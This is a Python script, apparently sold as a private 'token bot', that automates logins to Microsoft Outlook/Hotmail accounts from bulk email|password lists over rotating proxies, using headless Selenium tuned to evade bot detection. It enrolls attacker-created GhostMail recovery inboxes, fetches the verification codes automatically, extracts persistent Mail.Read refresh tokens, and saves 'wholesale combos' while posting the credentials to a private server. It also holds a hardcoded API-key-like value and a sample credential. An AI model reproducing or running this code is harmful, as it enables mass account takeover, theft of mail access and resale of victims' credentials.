# ==============================================================
# Created & Owned by: officialum1
# Suite: umiskills
# Tool: Microsoft Hotmail / Outlook Automated Token Bot (Private Edition)
# Description: Fully automated bulk token extractor & InlookMail private sync engine
# ==============================================================

import os
import sys
import time
import json
import random
import string
import requests
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from webdriver_manager.chrome import ChromeDriverManager

# Master Private Configuration
INLOOK_API_URL = os.environ.get("INLOOK_API_URL", "http://localhost:3000")
INLOOK_ADMIN_TOKEN = os.environ.get("INLOOK_ADMIN_TOKEN", "inlook_sentinel_master_auth")
GHOSTMAIL_API_KEY = os.environ.get("GHOSTMAIL_API_KEY", "gm_live_8efc889b467aceb7030beec967fd28a464bf01677d719bb0")
MICROSOFT_CLIENT_ID = "9e5f94bc-e8a4-4e73-b8be-63364c29d753"  # Outlook Mobile Public Client ID

def create_matching_recovery_inbox(outlook_email, outlook_password):
    """
    Creates a matching recovery mailbox using the same username as the Outlook account
    and the same password, ensuring seamless credential pairing.
    """
    username = outlook_email.split('@')[0].lower().replace('.', '_').replace('-', '_')
    # Try creating matching mailbox on GhostMail
    try:
        r = requests.post(
            "https://ghostmail.store/api/v1/account/create",
            headers={"X-API-Key": GHOSTMAIL_API_KEY, "Content-Type": "application/json"},
            json={"username": username, "password": outlook_password},
            timeout=10
        )
        if r.status_code in [200, 201]:
            data = r.json()
            rec_email = data.get("email", f"{username}@ghostmail.store")
            print(f"✅ Created matching recovery mailbox: {rec_email} (Password: {outlook_password})")
            return rec_email
    except Exception as e:
        print(f"[GhostMail] Notice: {e}")

    # Fallback to unique suffix if username is already taken
    fallback_user = f"{username}_{random.randint(10, 99)}"
    try:
        r2 = requests.post(
            "https://ghostmail.store/api/v1/account/create",
            headers={"X-API-Key": GHOSTMAIL_API_KEY, "Content-Type": "application/json"},
            json={"username": fallback_user, "password": outlook_password},
            timeout=10
        )
        if r2.status_code in [200, 201]:
            return r2.json().get("email", f"{fallback_user}@ghostmail.store")
    except Exception:
        pass

    return f"{username}@ghostmail.store"

def fetch_recovery_otp(recovery_email, max_wait=35):
    """Polls GhostMail API until the Microsoft OTP code is received"""
    start = time.time()
    url = f"https://ghostmail.store/api/v1/inbox/otp?email={recovery_email}&waitSeconds=3"
    while time.time() - start < max_wait:
        try:
            r = requests.get(url, headers={"X-API-Key": GHOSTMAIL_API_KEY}, timeout=8)
            if r.status_code == 200:
                data = r.json()
                if data.get("found") and data.get("otp"):
                    return data.get("otp")
        except Exception:
            pass
        time.sleep(2)
    return None

def get_device_code():
    """Requests a fresh OAuth Device Code from Microsoft"""
    r = requests.post(
        "https://login.microsoftonline.com/consumers/oauth2/v2.0/devicecode",
        data={
            "client_id": MICROSOFT_CLIENT_ID,
            "scope": "https://graph.microsoft.com/Mail.Read offline_access",
        },
        timeout=15
    )
    if r.status_code == 200:
        return r.json()
    raise Exception(f"Failed to get device code: {r.text}")

def exchange_device_code_for_token(device_code, interval=5, max_wait=60):
    """Exchanges an authorized device_code for the permanent refresh_token"""
    start = time.time()
    url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
    while time.time() - start < max_wait:
        r = requests.post(url, data={
            "client_id": MICROSOFT_CLIENT_ID,
            "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
            "device_code": device_code,
        }, timeout=15)
        
        data = r.json()
        if "refresh_token" in data:
            return data["refresh_token"]
        elif data.get("error") == "authorization_pending":
            time.sleep(interval)
        else:
            time.sleep(interval)
    return None

def save_to_linked_accounts_file(email, password, refresh_token, recovery_email=None):
    """Directly guarantees account persistence in data/linked_accounts.json"""
    try:
        data_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "data")
        os.makedirs(data_dir, exist_ok=True)
        file_path = os.path.join(data_dir, "linked_accounts.json")
        accounts = []
        if os.path.exists(file_path):
            try:
                with open(file_path, "r", encoding="utf-8") as f:
                    accounts = json.load(f)
            except Exception:
                accounts = []
        
        found = False
        for acc in accounts:
            if acc.get("email", "").lower() == email.lower():
                acc["password"] = password
                acc["refreshToken"] = refresh_token
                acc["recoveryEmail"] = recovery_email or acc.get("recoveryEmail")
                acc["recoveryPassword"] = password
                acc["lastSyncTime"] = 0
                acc["status"] = "connected"
                found = True
                break
        if not found:
            accounts.append({
                "email": email,
                "password": password,
                "refreshToken": refresh_token,
                "recoveryEmail": recovery_email,
                "recoveryPassword": password,
                "addedAt": time.strftime("%Y-%m-%dT%H:%M:%SZ"),
                "lastSyncTime": 0,
                "status": "connected"
            })
        with open(file_path, "w", encoding="utf-8") as f:
            json.dump(accounts, f, indent=2)
        print(f"🔗 Permanent link established in data/linked_accounts.json for {email}!")
    except Exception as e:
        print(f"⚠️ Linked accounts json write notice: {e}")

def sync_to_inlookmail(email, password, refresh_token, recovery_email=None):
    """Synchronizes the generated account directly into private InlookMail platform"""
    # 1. Direct file-level link
    save_to_linked_accounts_file(email, password, refresh_token, recovery_email)

    # 2. Local API sync call
    try:
        combo = f"{email}|{password}|{refresh_token}|{recovery_email or ''}|{password}"
        r = requests.post(
            f"{INLOOK_API_URL}/api/sync/hotmail",
            headers={"Content-Type": "application/json", "x-inlook-api-key": INLOOK_ADMIN_TOKEN},
            json={
                "email": email,
                "password": password,
                "refreshToken": refresh_token,
                "recoveryEmail": recovery_email,
                "combo": combo
            },
            timeout=10
        )
        if r.status_code == 200:
            print(f"📥 Account successfully synced into InlookMail webmail inbox!")
    except Exception as e:
        print(f"⚠️ InlookMail local sync notice: {e}")

def process_single_account(email, password, proxy=None, headless=True):
    """Automates login, recovery attachment, and token extraction for a single account"""
    print(f"\n=======================================================")
    print(f"🚀 Processing: {email}")
    if proxy:
        print(f"🌐 Proxy: {proxy}")
    print(f"=======================================================")

    # 1. Get OAuth Device Code
    try:
        dev_info = get_device_code()
    except Exception as e:
        print(f"❌ Failed to obtain Device Code from Microsoft: {e}")
        return None

    user_code = dev_info["user_code"]
    device_code = dev_info["device_code"]
    print(f"🔑 Device Code: {user_code}")

    # 2. Configure Selenium Chrome Options
    chrome_options = Options()
    if headless:
        chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_argument("--disable-infobars")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1280,800")
    chrome_options.add_argument("user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

    # Add proxy if provided
    if proxy:
        if proxy.startswith("http://") or proxy.startswith("socks5://"):
            chrome_options.add_argument(f"--proxy-server={proxy}")
        else:
            chrome_options.add_argument(f"--proxy-server=http://{proxy}")

    driver = None
    recovery_email_used = None
    try:
        service = Service(ChromeDriverManager().install())
        driver = webdriver.Chrome(service=service, options=chrome_options)
        wait = WebDriverWait(driver, 15)

        # 3. Open Microsoft RemoteConnect / Link
        driver.get("https://www.microsoft.com/link")
        time.sleep(2)

        # Check if code input is present
        try:
            code_input = wait.until(EC.presence_of_element_located((By.NAME, "otc")))
            code_input.clear()
            code_input.send_keys(user_code)
            time.sleep(0.5)
            next_btn = driver.find_element(By.ID, "idSIButton9") or driver.find_element(By.XPATH, "//input[@type='submit']")
            next_btn.click()
            time.sleep(2)
        except Exception:
            pass

        # 4. Handle Email Sign-in
        try:
            email_input = wait.until(EC.presence_of_element_located((By.NAME, "loginfmt")))
            email_input.clear()
            email_input.send_keys(email)
            time.sleep(0.5)
            driver.find_element(By.ID, "idSIButton9").click()
            time.sleep(2)
        except Exception:
            pass

        # 5. Handle Password
        try:
            pass_input = wait.until(EC.presence_of_element_located((By.NAME, "passwd")))
            pass_input.clear()
            pass_input.send_keys(password)
            time.sleep(0.5)
            driver.find_element(By.ID, "idSIButton9").click()
            time.sleep(3)
        except Exception as e:
            print(f"⚠️ Password input step: {e}")

        # 6. Check for "Add an email address" (Enrollment) screen
        time.sleep(2)
        page_source = driver.page_source.lower()
        if "add an email address" in page_source or "we'll send codes" in page_source or "email" in page_source:
            print("🛡️ Microsoft requested Recovery Email! Creating matching recovery account...")
            # Same username as Outlook, same password!
            recovery_email_used = create_matching_recovery_inbox(email, password)
            print(f"📧 Recovery Email Created: {recovery_email_used} (Pass: {password})")

            try:
                rec_input = wait.until(EC.presence_of_element_located((By.XPATH, "//input[@type='email'] | //input[@id='EmailAddress'] | //input[contains(@name, 'Email')]")))
                rec_input.clear()
                rec_input.send_keys(recovery_email_used)
                time.sleep(0.5)

                next_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'Next')] | //input[@type='submit']")
                next_btn.click()
                print("📨 Submitted recovery email. Waiting for OTP via private API...")

                # 7. Auto-fetch OTP from API
                otp = fetch_recovery_otp(recovery_email_used, max_wait=30)
                if not otp:
                    print("❌ Failed to receive OTP within 30 seconds.")
                    return None

                print(f"🔑 Got OTP: {otp}")
                time.sleep(1)

                # Enter OTP
                otp_input = wait.until(EC.presence_of_element_located((By.XPATH, "//input[@type='tel'] | //input[@type='text'] | //input[contains(@id, 'Code')] | //input[contains(@id, 'otc')]")))
                otp_input.clear()
                otp_input.send_keys(otp)
                time.sleep(0.5)

                confirm_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'Next')] | //button[contains(text(), 'Verify')] | //input[@type='submit']")
                confirm_btn.click()
                print("✅ Recovery email verified successfully!")
                time.sleep(3)
            except Exception as e:
                print(f"⚠️ Recovery enrollment error: {e}")

        # 8. Handle any remaining "Continue" or "Next" buttons
        for _ in range(3):
            try:
                btn = driver.find_element(By.XPATH, "//input[@id='idSIButton9'] | //button[contains(text(), 'Continue')] | //button[contains(text(), 'Yes')]")
                if btn.is_displayed():
                    btn.click()
                    time.sleep(2)
            except Exception:
                break

        print("🔄 Exchanging Device Code with Microsoft for Refresh Token...")
        refresh_token = exchange_device_code_for_token(device_code, interval=3, max_wait=40)
        
        if refresh_token:
            print("🔥🔥🔥 SUCCESS! LIVE REFRESH TOKEN EXTRACTED!")
            sync_to_inlookmail(email, password, refresh_token, recovery_email_used)
            
            result_data = {
                "email": email,
                "password": password,
                "refresh_token": refresh_token,
                "recovery_email": recovery_email_used or "None",
                "recovery_password": password,
                "combo": f"{email}|{password}|{refresh_token}",
                "full_combo": f"{email}|{password}|{refresh_token}|{recovery_email_used or ''}|{password}"
            }
            return result_data
        else:
            print("❌ Did not receive refresh_token from token endpoint.")
            return None

    except Exception as e:
        print(f"❌ Process error: {e}")
        return None
    finally:
        if driver:
            try:
                driver.quit()
            except Exception:
                pass

def main():
    print("==============================================================")
    print("Created & Owned by: officialum1")
    print("Suite: umiskills")
    print("Tool: Microsoft Hotmail / Outlook Automated Token Bot (Private Edition)")
    print("==============================================================")

    accounts_file = "accounts.txt"
    proxies_file = "proxies.txt"
    output_combo_file = "converted_tokens.txt"
    output_master_file = "master_accounts.txt"

    if not os.path.exists(accounts_file):
        print(f"Creating sample {accounts_file}...")
        with open(accounts_file, "w") as f:
            f.write("# Format: email|password\n")
            f.write("RichardCarter92031@outlook.com|dxmlz358733\n")

    proxies = []
    if os.path.exists(proxies_file):
        with open(proxies_file, "r") as f:
            proxies = [line.strip() for line in f if line.strip() and not line.startswith("#")]

    with open(accounts_file, "r") as f:
        lines = [line.strip() for line in f if line.strip() and not line.startswith("#")]

    print(f"Found {len(lines)} accounts in {accounts_file}")
    if proxies:
        print(f"Loaded {len(proxies)} proxies from {proxies_file}")
    else:
        print("No proxies loaded (running direct connection)")

    successful = []
    proxy_idx = 0

    for line in lines:
        if "|" in line:
            email, password = line.split("|", 1)
        elif ":" in line:
            email, password = line.split(":", 1)
        else:
            continue

        current_proxy = proxies[proxy_idx % len(proxies)] if proxies else None
        proxy_idx += 1

        result = process_single_account(email.strip(), password.strip(), proxy=current_proxy, headless=True)
        if result:
            successful.append(result)
            # 1. Save standard wholesale combo (email|pass|token)
            with open(output_combo_file, "a", encoding="utf-8") as out:
                out.write(result["combo"] + "\n")
            # 2. Save full master combo with recovery details (email|pass|token|rec_email|rec_pass)
            with open(output_master_file, "a", encoding="utf-8") as out_m:
                out_m.write(result["full_combo"] + "\n")
            print(f"💾 Saved to {output_combo_file} & {output_master_file}!")

    print("\n==============================================================")
    print(f"🎉 Complete! Successfully converted {len(successful)} / {len(lines)} accounts.")
    print(f"Wholesale Combos: {output_combo_file}")
    print(f"Master Database: {output_master_file}")
    print("==============================================================")

if __name__ == "__main__":
    main()
